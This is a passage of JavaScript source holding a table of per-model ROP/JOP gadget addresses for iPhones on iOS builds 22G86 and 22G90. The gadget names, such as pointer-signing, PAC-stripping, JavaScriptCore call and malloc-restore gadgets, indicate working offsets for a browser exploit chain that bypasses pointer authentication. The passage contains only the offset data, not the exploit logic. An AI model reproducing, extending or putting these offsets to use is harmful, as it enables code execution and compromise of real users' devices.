      tcall_DSSG: 0x1a9b79b10n,
      tcall_RLG: 0x20dd6e178n,
      tcall_X0LG: 0x21f039150n,
      transformSurface_gadget: 0x21018cb70n,
      xpac_gadget: 0x1b6424a08n,
   },
   "iPhone16,2_22G86": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23a9fb02cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24d041ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29acn,
      load_x1x3x8: 0x26243b98cn,
      malloc_restore_0_gadget: 0x18fc3728cn,
      malloc_restore_1_gadget: 0x1ca6e95c8n,
      malloc_restore_2_gadget: 0x1a95fd6c8n,
      malloc_restore_3_gadget: 0x1901c5d34n,
      mov_x0_x22: 0x193fdb8d4n,
      self_loop: 0x18ff78d38n,
      store_x0_x0: 0x1941d89b8n,
      str_x1_x2: 0x1e6966b00n,
      tcall_CRLG: 0x23ed712ecn,
      tcall_CSSG: 0x1ad430c3cn,
      tcall_DG: 0x1e02c73f8n,
      tcall_DSSG: 0x1a9b79b10n,
      tcall_RLG: 0x20dd6e178n,
      tcall_X0LG: 0x21f039150n,
      transformSurface_gadget: 0x21018cb70n,
      xpac_gadget: 0x1b6424a08n,
   },
   "iPhone17,1_22G86": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23a9fb02cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24c921ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29acn,
      load_x1x3x8: 0x261d1b98cn,
      malloc_restore_0_gadget: 0x18fc3728cn,
      malloc_restore_1_gadget: 0x1ca6e95c8n,
      malloc_restore_2_gadget: 0x1a95fd6c8n,
      malloc_restore_3_gadget: 0x1901c5d34n,
      mov_x0_x22: 0x193fdb8d4n,
      self_loop: 0x18ff78d38n,
      store_x0_x0: 0x1941d89b8n,
      str_x1_x2: 0x1e6966b00n,
      tcall_CRLG: 0x23ed712ecn,
      tcall_CSSG: 0x1ad430c3cn,
      tcall_DG: 0x1e02c73f8n,
      tcall_DSSG: 0x1a9b79b10n,
      tcall_RLG: 0x20dd6e178n,
      tcall_X0LG: 0x21f039150n,
      transformSurface_gadget: 0x21018cb70n,
      xpac_gadget: 0x1b6424a08n,
   },
   "iPhone17,2_22G86": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23a9fb02cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24c921ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29acn,
      load_x1x3x8: 0x261d1b98cn,
      malloc_restore_0_gadget: 0x18fc3728cn,
      malloc_restore_1_gadget: 0x1ca6e95c8n,
      malloc_restore_2_gadget: 0x1a95fd6c8n,
      malloc_restore_3_gadget: 0x1901c5d34n,
      mov_x0_x22: 0x193fdb8d4n,
      self_loop: 0x18ff78d38n,
      store_x0_x0: 0x1941d89b8n,
      str_x1_x2: 0x1e6966b00n,
      tcall_CRLG: 0x23ed712ecn,
      tcall_CSSG: 0x1ad430c3cn,
      tcall_DG: 0x1e02c73f8n,
      tcall_DSSG: 0x1a9b79b10n,
      tcall_RLG: 0x20dd6e178n,
      tcall_X0LG: 0x21f039150n,
      transformSurface_gadget: 0x21018cb70n,
      xpac_gadget: 0x1b6424a08n,
   },
   "iPhone17,3_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9f302cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c919ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26197398cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed692ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd66178n,
      tcall_X0LG: 0x21f031150n,
      transformSurface_gadget: 0x210184b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone17,4_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9f302cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c919ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26197398cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed692ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd66178n,
      tcall_X0LG: 0x21f031150n,
      transformSurface_gadget: 0x210184b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone17,5_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9ef02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c915ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x2616e198cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed652ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd62178n,
      tcall_X0LG: 0x21f02d150n,
      transformSurface_gadget: 0x210180b70n,
      xpac_gadget: 0x1b6420a08n,
   },

   "iPhone11,2_4_6_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23abd402cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c61dea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x260d6698cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ef4e2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4e178n,
      tcall_X0LG: 0x21f007150n,
      transformSurface_gadget: 0x21016cb70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone11,8_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23ab9802cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c5e1ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x260d5198cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ef122ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4a178n,
      tcall_X0LG: 0x21f003150n,
      transformSurface_gadget: 0x210168b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone12,1_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23ab9802cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c625ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x260e3b98cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ef122ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4a178n,
      tcall_X0LG: 0x21f003150n,
      transformSurface_gadget: 0x210168b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone12,3_5_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23ab9802cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c625ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x260e3b98cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ef122ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4a178n,
      tcall_X0LG: 0x21f003150n,
      transformSurface_gadget: 0x210168b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone12,8_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23aaba02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c53dea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x260d8398cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ee302ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4e178n,
      tcall_X0LG: 0x21f007150n,
      transformSurface_gadget: 0x21016cb70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone13,1_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9d702cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c800ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x2610de98cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed4d2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4e178n,
      tcall_X0LG: 0x21f01a150n,
      transformSurface_gadget: 0x21016cb70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone13,2_3_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9d702cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c800ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26147598cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed4d2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4e178n,
      tcall_X0LG: 0x21f01a150n,
      transformSurface_gadget: 0x21016cb70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone13,4_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9d702cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c800ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26147598cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed4d2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4e178n,
      tcall_X0LG: 0x21f01a150n,
      transformSurface_gadget: 0x21016cb70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,2_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9ab02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c848ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26183b98cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed212ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd52178n,
      tcall_X0LG: 0x21f01e150n,
      transformSurface_gadget: 0x210170b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,3_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9ab02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c848ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26183b98cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed212ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd52178n,
      tcall_X0LG: 0x21f01e150n,
      transformSurface_gadget: 0x210170b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,4_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9a702cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c844ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x2614a598cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed1d2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4e178n,
      tcall_X0LG: 0x21f01a150n,
      transformSurface_gadget: 0x21016cb70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,5_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9a702cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c844ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x2614a598cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed1d2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4e178n,
      tcall_X0LG: 0x21f01a150n,
      transformSurface_gadget: 0x21016cb70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,6_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a91f02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c7b8ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26145098cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ec952ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd52178n,
      tcall_X0LG: 0x21f01e150n,
      transformSurface_gadget: 0x210170b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,7_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9bb02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c858ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26186198cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed312ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd62178n,
      tcall_X0LG: 0x21f02e150n,
      transformSurface_gadget: 0x210180b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,8_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9bb02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c858ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26186198cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed312ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd62178n,
      tcall_X0LG: 0x21f02e150n,
      transformSurface_gadget: 0x210180b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone15,2_22G90": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23a9ff02cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24c89dea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29acn,
      load_x1x3x8: 0x261c5398cn,
      malloc_restore_0_gadget: 0x18fc3728cn,
      malloc_restore_1_gadget: 0x1ca6e95c8n,
      malloc_restore_2_gadget: 0x1a95fd6c8n,
      malloc_restore_3_gadget: 0x1901c5d34n,
      mov_x0_x22: 0x193fdb8d4n,
      self_loop: 0x18ff78d38n,
      store_x0_x0: 0x1941d89b8n,
      str_x1_x2: 0x1e6966b00n,
      tcall_CRLG: 0x23ed752ecn,
      tcall_CSSG: 0x1ad430c3cn,
      tcall_DG: 0x1e02c73f8n,
      tcall_DSSG: 0x1a9b79b10n,
      tcall_RLG: 0x20dd66178n,
      tcall_X0LG: 0x21f032150n,
      transformSurface_gadget: 0x210184b70n,
      xpac_gadget: 0x1b6424a08n,
   },
   "iPhone15,3_22G90": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23a9ff02cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24c89dea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29acn,
      load_x1x3x8: 0x261c5398cn,
      malloc_restore_0_gadget: 0x18fc3728cn,
      malloc_restore_1_gadget: 0x1ca6e95c8n,
      malloc_restore_2_gadget: 0x1a95fd6c8n,
      malloc_restore_3_gadget: 0x1901c5d34n,
      mov_x0_x22: 0x193fdb8d4n,
      self_loop: 0x18ff78d38n,
      store_x0_x0: 0x1941d89b8n,
      str_x1_x2: 0x1e6966b00n,
      tcall_CRLG: 0x23ed752ecn,
      tcall_CSSG: 0x1ad430c3cn,
      tcall_DG: 0x1e02c73f8n,
      tcall_DSSG: 0x1a9b79b10n,
      tcall_RLG: 0x20dd66178n,
      tcall_X0LG: 0x21f032150n,
      transformSurface_gadget: 0x210184b70n,
      xpac_gadget: 0x1b6424a08n,
   },
   "iPhone15,4_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9ff02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c89dea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x2618fb98cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed752ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd66178n,
      tcall_X0LG: 0x21f032150n,
      transformSurface_gadget: 0x210184b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone15,5_22G90": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9ff02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c89dea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x2618fb98cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed752ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd66178n,
      tcall_X0LG: 0x21f032150n,
      transformSurface_gadget: 0x210184b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone16,1_22G90": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23aa0302cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24d051ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
